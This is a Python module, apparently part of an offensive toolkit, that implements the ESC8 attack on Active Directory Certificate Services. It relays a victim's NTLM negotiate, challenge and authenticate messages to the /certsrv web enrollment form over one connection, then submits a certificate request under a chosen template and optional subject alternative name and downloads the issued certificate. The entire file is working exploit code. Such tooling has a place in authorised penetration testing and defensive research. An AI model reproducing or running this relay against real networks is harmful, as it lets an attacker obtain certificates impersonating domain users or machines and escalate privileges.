"""Certificate enrollment over a relayed NTLM authentication to AD CS web enrollment (ESC8).

NTLM authenticates a connection, not a request, so the challenge handed back to the victim
and the victim's response must travel on one keep-alive connection to the CA. That same
connection then carries the certificate request, which is why the relay and the enrollment
client are one object rather than two.

The private key never reaches this module: the caller supplies a PKCS#10 request and
receives the issued certificate.
"""

from __future__ import annotations

import re
from urllib.parse import urlencode, urlsplit

from cryptography import x509
from cryptography.hazmat.primitives import serialization

from ce2t.exceptions import ConfigurationError, TransportError
from ce2t.models.certificate import Disposition, EnrollmentOutcome
from ce2t.transport.http_endpoint import (
    Session,
    authorization,
    challenge_token,
    ntlm_scheme,
)

# The web enrollment submission form and the issued-certificate download.
SUBMIT_PATH = "/certsrv/certfnsh.asp"
RETRIEVE_FILE = "certnew.cer"
FORM_TYPE = "application/x-www-form-urlencoded"
# certsrv reports the outcome in the HTML it returns, not in the HTTP status.
ISSUED = re.compile(rb"certnew\.cer\?ReqID=(\d+)", re.IGNORECASE)
PENDING = re.compile(rb"certpend\.asp\?reqid=(\d+)", re.IGNORECASE)
DENIED = re.compile(rb"denied", re.IGNORECASE)
# Both the pending and the denied page state "Your Request Id is 14."
REQUEST_ID = re.compile(rb"request id is (\d+)", re.IGNORECASE)
TAGS = re.compile(rb"<[^>]+>")
# A DER certificate starts with a SEQUENCE tag; an HTML error page does not.
DER_SEQUENCE = 0x30
MESSAGE_LIMIT = 200
# Certificate Enrollment Web Service URLs, which speak WSTEP SOAP instead of this form.
CES_MARKERS = ("/service.svc", "_ces_", "_cep_")


class WebEnrollment:
    """One /certsrv connection whose NTLM authentication is supplied by a relayed victim."""

    def __init__(self, url: str, *, address: str = "") -> None:
        parts = urlsplit(url)
        scheme = parts.scheme.casefold()
        if scheme not in {"http", "https"}:
            raise ConfigurationError(f"{url} is not an HTTP or HTTPS enrollment URL")
        host = parts.hostname or ""
        if not host:
            raise ConfigurationError(f"{url} names no enrollment host")
        path = parts.path or "/"
        if any(marker in path.casefold() for marker in CES_MARKERS):
            raise ConfigurationError(
                f"{url} is a Certificate Enrollment Web Service endpoint. Relaying to it "
                "requires WSTEP SOAP enrollment, which is not implemented; target the "
                f"{SUBMIT_PATH} web enrollment site instead"
            )
        https = scheme == "https"
        self.url = url
        # A bare host or directory URL means the standard submission form.
        self._submit = SUBMIT_PATH if path in {"/", "/certsrv", "/certsrv/"} else path
        self._root = self._submit.rpartition("/")[0]
        self._scheme = ""
        try:
            self._session = Session(
                address or host, host, parts.port or (443 if https else 80), https
            )
        except OSError as exc:
            raise TransportError(
                f"The enrollment endpoint {url} is unreachable ({type(exc).__name__})"
            ) from exc

    def negotiate(self) -> str:
        """Discover the offered NTLM scheme before a victim's authentication is spent."""
        status, offered, _ = self._session.request("GET", self._submit)
        if status != 401:
            raise TransportError(
                f"{self.url} answered {status} without an authentication challenge, "
                "so there is nothing to relay"
            )
        scheme = ntlm_scheme(offered)
        if scheme is None:
            raise TransportError(f"{self.url} does not offer NTLM authentication")
        self._scheme = scheme
        return scheme

    def challenge(self, negotiate_message: bytes) -> bytes:
        """Forward the victim's NTLM NEGOTIATE and return the CA's CHALLENGE."""
        scheme = self._scheme or self.negotiate()
        status, offered, _ = self._session.request(
            "GET", self._submit, authorization=authorization(scheme, negotiate_message)
        )
        challenge = challenge_token(scheme, offered) if status == 401 else None
        if challenge is None:
            raise TransportError(
                f"{self.url} returned no NTLM challenge for the relayed negotiation "
                f"(status {status})"
            )
        return challenge

    def complete(self, authenticate_message: bytes) -> None:
        """Forward the victim's NTLM AUTHENTICATE, authenticating this connection as them."""
        if not self._scheme:
            raise TransportError("The relayed challenge must be requested before completing it")
        status, _, _ = self._session.request(
            "GET", self._submit, authorization=authorization(self._scheme, authenticate_message)
        )
        if status == 401:
            raise TransportError(
                "The CA rejected the relayed authentication. Extended Protection for "
                "Authentication or SMB signing on the victim's side both cause this"
            )
        if status >= 400:
            raise TransportError(f"{self.url} answered {status} to the relayed authentication")

    def enroll(self, csr: bytes, template: str, san: str = "") -> EnrollmentOutcome:
        """Submit a certificate request on the authenticated connection."""
        attributes = [f"CertificateTemplate:{template}"]
        if san:
            attributes.append(san)
        body = urlencode(
            {
                "Mode": "newreq",
                "CertRequest": _pem(csr),
                # certsrv splits the attribute block on CRLF, as MS-WCCE does on LF.
                "CertAttrib": "\r\n".join(attributes),
                "TargetStoreFlags": "0",
                "SaveCert": "yes",
                "ThumbPrint": "",
            }
        ).encode()
        status, _, page = self._session.request(
            "POST", self._submit, body=body, content_type=FORM_TYPE
        )
        if status == 401:
            raise TransportError(
                "The relayed authentication did not survive the submission; the connection "
                "was no longer authenticated"
            )
        if status >= 400:
            raise TransportError(f"The enrollment form answered {status}")
        return self._outcome(page)

    def close(self) -> None:
        self._session.close()

    def _outcome(self, page: bytes) -> EnrollmentOutcome:
        issued = ISSUED.search(page)
        if issued is not None:
            request_id = int(issued.group(1))
            return self._retrieve(request_id)
        pending = PENDING.search(page)
        if pending is not None:
            return EnrollmentOutcome(
                disposition=Disposition.PENDING,
                request_id=int(pending.group(1)),
                message=_message(page),
            )
        identifier = REQUEST_ID.search(page)
        request_id = int(identifier.group(1)) if identifier is not None else 0
        if DENIED.search(page) is not None:
            return EnrollmentOutcome(
                disposition=Disposition.DENIED, request_id=request_id, message=_message(page)
            )
        return EnrollmentOutcome(
            disposition=Disposition.FAILED, request_id=request_id, message=_message(page)
        )

    def _retrieve(self, request_id: int) -> EnrollmentOutcome:
        """Download the certificate the submission page says was issued."""
        # Enc=bin returns the DER certificate; Enc=b64 would return a PEM text page.
        status, _, body = self._session.request(
            "GET", f"{self._root}/{RETRIEVE_FILE}?ReqID={request_id}&Enc=bin"
        )
        if status != 200 or not body or body[0] != DER_SEQUENCE:
            return EnrollmentOutcome(
                disposition=Disposition.FAILED,
                request_id=request_id,
                message=f"Request {request_id} was issued but could not be downloaded",
                errors=(f"Certificate download answered {status}",),
            )
        return EnrollmentOutcome(
            disposition=Disposition.ISSUED, request_id=request_id, certificate=body
        )


def _pem(csr: bytes) -> str:
    """Validate the request before a relayed authentication is spent on it."""
    try:
        request = x509.load_der_x509_csr(csr)
    except ValueError as exc:
        raise ConfigurationError(
            "The certificate request is not a valid PKCS#10 structure"
        ) from exc
    return request.public_bytes(serialization.Encoding.PEM).decode("ascii")


def _message(page: bytes) -> str:
    """A short readable summary of a certsrv response page, for diagnostics."""
    text = TAGS.sub(b" ", page).decode("utf-8", "replace")
    collapsed = " ".join(text.split())
    return collapsed[:MESSAGE_LIMIT]
